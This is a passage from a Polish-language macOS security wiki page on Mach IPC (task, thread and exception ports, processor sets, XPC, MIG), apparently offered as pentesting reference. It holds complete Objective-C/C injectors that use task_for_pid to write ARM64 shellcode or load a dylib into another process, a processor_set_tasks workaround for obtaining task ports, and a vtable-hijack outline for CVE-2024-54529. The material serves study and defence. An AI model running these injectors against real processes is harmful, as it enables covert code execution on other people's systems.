- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Pobiera prawo SEND do portu zadania powiązanego z zadaniem określonym przez `pid` i przekazuje je wskazanemu `target_task_port` (który zwykle należy do zadania wywołującego, używającego `mach_task_self()`, ale może też być portem SEND do innego zadania).
- `pid_for_task(task, &pid)`: Mając prawo SEND do zadania, ustala, z którym PID-em jest ono powiązane.

Aby wykonywać działania w ramach zadania, zadanie potrzebowało prawa `SEND` do samego siebie, uzyskiwanego przez wywołanie `mach_task_self()` (które używa `task_self_trap` (28)). Dzięki temu uprawnieniu zadanie może wykonywać różne działania, takie jak:

- `task_threads`: Uzyskaj prawo SEND do wszystkich portów wątków zadania
- `task_info`: Uzyskaj informacje o zadaniu
- `task_suspend/resume`: Zawieś lub wznów zadanie
- `task_[get/set]_special_port`
- `thread_create`: Utwórz wątek
- `task_[get/set]_state`: Kontroluj stan zadania
- i więcej można znaleźć w [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Pamiętaj, że mając prawo SEND do portu zadania **innego zadania**, można wykonywać takie działania na innym zadaniu.

Ponadto port zadania jest również portem **`vm_map`**, który pozwala wywołującemu **odczytywać i modyfikować pamięć** wewnątrz zadania za pomocą funkcji takich jak `vm_read()` i `vm_write()`. Oznacza to, że zadanie mające prawa SEND do portu zadania innego zadania może **wstrzyknąć kod do tego zadania**.

Pamiętaj, że ponieważ **jądro również jest zadaniem**, jeśli komuś uda się uzyskać **uprawnienia SEND** do **`kernel_task`**, będzie mógł sprawić, by jądro wykonało dowolne działania (jailbreaki).

- Wywołaj `mach_task_self()`, aby **uzyskać nazwę** tego portu dla zadania wywołującego. Port ten jest **dziedziczony** wyłącznie przez **`exec()`**; nowe zadanie utworzone za pomocą `fork()` otrzymuje nowy port zadania (szczególnym przypadkiem jest zadanie otrzymujące nowy port zadania również po `exec()` w pliku binarnym suid). Jedynym sposobem na utworzenie zadania i uzyskanie jego portu jest wykonanie „[tańca zamiany portów](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html)” podczas wywołania `fork()`.
- Oto ograniczenia dostępu do portu (z `macos_task_policy` z pliku binarnego `AppleMobileFileIntegrity`):
  - Jeśli aplikacja ma **uprawnienie `com.apple.security.get-task-allow`**, procesy **tego samego użytkownika mogą uzyskać dostęp do portu zadania** (jest ono często dodawane przez Xcode na potrzeby debugowania). Proces **notaryzacji** nie zezwoli na to w wydaniach produkcyjnych.
  - Aplikacje z uprawnieniem **`com.apple.system-task-ports`** mogą uzyskać **port zadania dowolnego** procesu, z wyjątkiem jądra. W starszych wersjach uprawnienie to nazywało się **`task_for_pid-allow`**. Jest ono przyznawane wyłącznie aplikacjom Apple.
  - **Root może uzyskać dostęp do portów zadań** aplikacji, które **nie** zostały skompilowane ze **wzmocnionym** środowiskiem uruchomieniowym (i nie pochodzą od Apple).

**Port nazwy zadania:** Nieuprzywilejowana wersja _portu zadania_. Odnosi się do zadania, ale nie pozwala nim sterować. Jedyną rzeczą, która wydaje się być za jego pośrednictwem dostępna, jest `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Porty wątków

Wątki również mają przypisane porty, widoczne dla zadania wywołującego **`task_threads`** oraz dla procesora za pośrednictwem `processor_set_threads`. Prawo SEND do portu wątku pozwala używać funkcji z podsystemu `thread_act`, takich jak:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Dowolny wątek może uzyskać ten port, wywołując **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Wstrzykiwanie shellcode’u do wątku przez port zadania

Możesz pobrać shellcode z:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Skompiluj** poprzedni program i dodaj **uprawnienia**, aby móc wstrzykiwać kod jako ten sam użytkownik (w przeciwnym razie trzeba będzie użyć **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Aby to działało w iOS, potrzebujesz uprawnienia `dynamic-codesigning`, aby móc utworzyć wykonywalny obszar pamięci z prawem zapisu.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Wstrzykiwanie dylib do wątku za pośrednictwem portu zadania

W macOS **wątkami** można manipulować za pośrednictwem **Mach** lub przy użyciu API `pthread` z **posix**. Wątek, który utworzyliśmy podczas poprzedniego wstrzyknięcia, został utworzony przy użyciu API Mach, więc **nie jest zgodny z posix**.

Możliwe było **wstrzyknięcie prostego shellcode’u**, aby wykonać polecenie, ponieważ **nie musiał on działać z API zgodnymi z posix**, a jedynie z Mach. **Bardziej złożone wstrzyknięcia** wymagałyby, aby **wątek** był również **zgodny z posix**.

Dlatego, aby **ulepszyć wątek**, powinien on wywołać **`pthread_create_from_mach_thread`**, które **utworzy prawidłowy pthread**. Następnie ten nowy pthread mógłby **wywołać dlopen**, aby **załadować dylib** z systemu. Zamiast więc pisać nowy shellcode do wykonywania różnych działań, można załadować niestandardowe biblioteki.<sup>[[2]](#references)</sup>

**Przykładowe dyliby** znajdziesz w (na przykład tę, która generuje log, którego można potem nasłuchiwać):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Przejęcie wątku za pośrednictwem portu zadania <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

W tej technice przejmowany jest wątek procesu:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="wykrywanie-task-port-injection"></span><span class="translation-source-anchor" id="task-port-injection-detection"></span>Wykrywanie wstrzykiwania przez port zadania

Wywołanie `task_for_pid` lub `thread_create_*` zwiększa licznik w strukturze task jądra, do którego można uzyskać dostęp z trybu użytkownika, wywołując task_info(task, TASK_EXTMOD_INFO, ...)

## <span class="translation-source-anchor" id="exception-ports"></span>Porty wyjątków

Gdy w wątku wystąpi wyjątek, jest on wysyłany do wyznaczonego portu wyjątków tego wątku. Jeśli wątek go nie obsłuży, zostaje wysłany do portów wyjątków zadania. Jeśli zadanie go nie obsłuży, zostaje wysłany do portu hosta zarządzanego przez launchd (gdzie zostanie potwierdzony). Nazywa się to triage wyjątków.

Zauważ, że ostatecznie raport zwykle trafi do demona ReportCrash, jeśli wyjątek nie zostanie prawidłowo obsłużony. Możliwe jest jednak, aby inny wątek w tym samym zadaniu obsłużył wyjątek; tak właśnie działają narzędzia do raportowania awarii, takie jak `PLCreashReporter`.

## <span class="translation-source-anchor" id="other-objects"></span>Inne obiekty

### <span class="translation-source-anchor" id="clock"></span>Zegar

Każdy użytkownik może uzyskać dostęp do informacji o zegarze, jednak aby ustawić godzinę lub zmienić inne ustawienia, trzeba mieć uprawnienia roota.

Aby uzyskać informacje, można wywołać funkcje z podsystemu `clock`, takie jak: `clock_get_time`, `clock_get_attributtes` lub `clock_alarm`\
Aby zmodyfikować wartości, można użyć podsystemu `clock_priv` z funkcjami takimi jak `clock_set_time` i `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Procesory i zestaw procesorów

API procesora umożliwiają kontrolowanie pojedynczego procesora logicznego za pomocą funkcji takich jak `processor_start`, `processor_exit`, `processor_info` i `processor_get_assignment`.

Ponadto API **zestawu procesorów** zapewnia sposób grupowania wielu procesorów. Można pobrać domyślny zestaw procesorów, wywołując **`processor_set_default`**.\
Oto kilka interesujących API do interakcji z zestawem procesorów:

- `processor_set_statistics`
- `processor_set_tasks`: Zwraca tablicę praw do wysyłania dla wszystkich zadań w zestawie procesorów
- `processor_set_threads`: Zwraca tablicę praw do wysyłania dla wszystkich wątków w zestawie procesorów
- `processor_set_stack_usage`
- `processor_set_info`

Jak wspomniano w [**tym wpisie**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), w przeszłości pozwalało to obejść wspomniane wcześniej zabezpieczenie i uzyskać porty zadań w innych procesach, aby nimi sterować, wywołując **`processor_set_tasks`** i uzyskując port hosta w każdym procesie.<sup>[[10]](#references)</sup>\
Obecnie do użycia tej funkcji potrzebne są uprawnienia roota, a ponieważ jest ona chroniona, można uzyskać te porty tylko w niezabezpieczonych procesach.<sup>[[10]](#references)</sup>

Możesz to wypróbować za pomocą:

<details>

<summary><strong>kod processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="podstawowe-informacje-1"></span><span class="translation-source-anchor" id="basic-information-1"></span>Informacje podstawowe

XPC, czyli komunikacja między procesami (inter-Process Communication) w XNU (jądrze używanym przez macOS), to framework służący do **komunikacji między procesami** w systemach macOS i iOS. XPC zapewnia mechanizm umożliwiający **bezpieczne, asynchroniczne wywoływanie metod między różnymi procesami** w systemie. Jest częścią modelu bezpieczeństwa Apple, który pozwala na **tworzenie aplikacji z rozdzielonymi uprawnieniami**, w których każdy **komponent** działa z **uprawnieniami niezbędnymi** do wykonania swojego zadania, ograniczając tym samym potencjalne szkody spowodowane naruszeniem bezpieczeństwa procesu.

Więcej informacji o tym, jak działa ta **komunikacja** i jak **może być podatna na ataki**, znajdziesz tutaj:


{{#ref}}
macos-xpc/
{{#endref}}

## <span class="translation-source-anchor" id="mig---mach-interface-generator"></span>MIG — Mach Interface Generator

MIG stworzono, aby **uprościć proces tworzenia kodu Mach IPC**. Wynika to z tego, że programowanie RPC wymaga wykonywania wielu powtarzalnych czynności (pakowania argumentów, wysyłania komunikatu, rozpakowywania danych na serwerze...).

MIG zasadniczo **generuje wymagany kod**, który umożliwia serwerowi i klientowi komunikację na podstawie podanej definicji (w IDL — języku definicji interfejsu). Nawet jeśli wygenerowany kod jest mało czytelny, programista musi jedynie go zaimportować, a jego własny kod będzie znacznie prostszy niż wcześniej.

Więcej informacji znajdziesz tutaj:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Pomylenie typów w handlerze MIG -> przejęcie łańcucha wskaźników vtable przez fałszywy wskaźnik vtable

Jeśli handler MIG **pobiera obiekt C++ na podstawie identyfikatora dostarczonego w komunikacie Mach** (np. z wewnętrznej mapy obiektów), a następnie **zakłada, że obiekt ma określony konkretny typ, nie sprawdzając jego rzeczywistego typu dynamicznego**, późniejsze wywołania wirtualne mogą zostać przekierowane przez wskaźniki kontrolowane przez atakującego. W usłudze `com.apple.audio.audiohald` procesu `coreaudiod` (CVE-2024-54529) funkcja `_XIOContext_Fetch_Workgroup_Port` używała pobranego obiektu `HALS_Object` jako `ioct` i wykonywała wywołanie przez vtable za pomocą:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Ponieważ `rax` pochodzi z **wielokrotnego dereferencjonowania**, wykorzystanie podatności wymaga uporządkowanego łańcucha wskaźników, a nie pojedynczego nadpisania. Przykładowy działający układ:

1. W **obiekcie pomylonym na stercie** (traktowanym jako `ioct`) umieść **wskaźnik pod +0x68** prowadzący do pamięci kontrolowanej przez atakującego.
2. W tej kontrolowanej pamięci umieść **wskaźnik pod +0x0** prowadzący do **fałszywej vtable**.
3. W fałszywej vtable zapisz **cel wywołania pod +0x168**, aby procedura obsługi przeskoczyła do kodu wybranego przez atakującego podczas dereferencjonowania `[rax+0x168]`.

W ujęciu koncepcyjnym:

```
HALS_Object + 0x68  -> controlled_object
